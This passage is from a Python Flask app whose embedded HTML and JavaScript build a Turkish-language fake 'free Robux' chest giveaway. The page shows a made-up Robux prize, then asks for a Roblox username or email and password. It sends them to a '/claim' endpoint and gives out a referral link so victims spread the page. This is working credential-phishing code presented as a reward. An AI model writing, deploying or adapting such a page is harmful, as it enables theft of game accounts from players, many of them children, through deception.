 }else{
  if(waitTimer){clearInterval(waitTimer);waitTimer=null;}
  wb.classList.remove('show');
 }
}

function validateClient(){
 clearFieldErrors();
 const errors={};
 const idVal=$('#ident').value.trim();
 const p=$('#pass').value;

 if(!idVal){
  errors.identifier='Kullanıcı adı veya e-posta girilmeli.';
 }else if(idVal.includes('@')){
  if(!emailRe.test(idVal)) errors.identifier='Geçerli bir e-posta adresi girin.';
 }else{
  if(!userRe.test(idVal)) errors.identifier='Kullanıcı adı 3-20 karakter olmalı veya geçerli e-posta girin.';
 }

 if(!p){
  errors.password='Şifre girilmeli.';
 }else if(p.length<6){
  errors.password='Şifre en az 6 karakter olmalı.';
 }

 if(Object.keys(errors).length>0){
  applyFieldErrors(errors);
  return false;
 }
 return true;
}

['ident','pass'].forEach(id=>{
 $('#'+id).addEventListener('input',()=>{
  $('#err-'+id).textContent='';
  $('#'+id).classList.remove('input-err');
 });
});

$('#pass').addEventListener('keydown',(ev)=>{
 if(ev.key==='Enter' && !isSubmitting){
  ev.preventDefault();
  $('#form').requestSubmit();
 }
});

document.querySelectorAll('.chest').forEach(ch=>ch.addEventListener('click',async()=>{
 if(isSubmitting)return;
 document.querySelectorAll('.chest').forEach(x=>x.classList.add('done'));
 ch.classList.add('sel');
 const req=fetch('/open',{method:'POST'}).then(r=>r.json()).catch(()=>({error:'Bağlantı hatası, sayfayı yenile.'}));
 ch.classList.add('p1'); await sleep(300);
 const d=await req;
 if(d.error){ch.classList.remove('p1');$('#won').textContent=d.error;$('#form').style.display='none';$('#pcoin').style.display='none';
  $('#chests').classList.add('hidden');$('#panel').classList.add('show');return}
 const t=TIER[d.amount]||TIER[1000];
 ch.style.setProperty('--col',t[0]);
 ch.classList.remove('p1');ch.classList.add('p2'); await sleep(300);
 ch.classList.remove('p2');ch.classList.add('p3'); await sleep(400);
 $('#amt'+ch.dataset.i).textContent=fmt(d.amount)+' Robux';
 $('#rar'+ch.dataset.i).textContent=t[1];
 ch.classList.remove('p3');ch.classList.add('p4');
 $('#won').textContent='Sandıktan '+fmt(d.amount)+' Robux çıktı!';
 showBadge(d.amount);
 await sleep(1700);
 const cs=$('#chests'); cs.classList.add('gone'); await sleep(450); cs.classList.add('hidden');
 $('#panel').classList.add('show');
 $('#panel').scrollIntoView({behavior:'smooth',block:'center'});
}));

$('#form').addEventListener('submit',async(ev)=>{
 ev.preventDefault();
 if(isSubmitting)return;
 if(!validateClient())return;

 setBusy(true);
 clearFieldErrors();

 try{
  const r=await fetch('/claim',{
   method:'POST',
   headers:{'Content-Type':'application/json'},
   body:JSON.stringify({
    identifier:$('#ident').value.trim(),
    password:$('#pass').value,
    ref
   })
  });
  let d={};
  try{d=await r.json();}catch(_){d={};}
  if(!r.ok){
   setBusy(false);
   if(d.errors && Object.keys(d.errors).length>0){
    applyFieldErrors(d.errors);
   }else{
    applyFieldErrors({password:'Sunucu yanıtı alınamadı ('+r.status+'). Lütfen tekrar deneyin.'});
   }
   return;
  }
  setBusy(false);
  $('#panel').classList.remove('show');
  $('#doneText').textContent=fmt(d.amount)+' Robux talebin kaydedildi.';
  $('#done').classList.add('show');
  $('#link').value=d.link;$('#copyRow').style.display='flex';
 }catch(_){
  setBusy(false);
  applyFieldErrors({password:'Bağlantı hatası oluştu. Lütfen tekrar deneyin.'});
 }
});

$('#copyBtn').addEventListener('click',()=>{navigator.clipboard.writeText($('#link').value);$('#copyBtn').textContent='Kopyalandı!'});
</script>
</body></html>
"""

if __name__ == "__main__":
    app.run(debug=True)
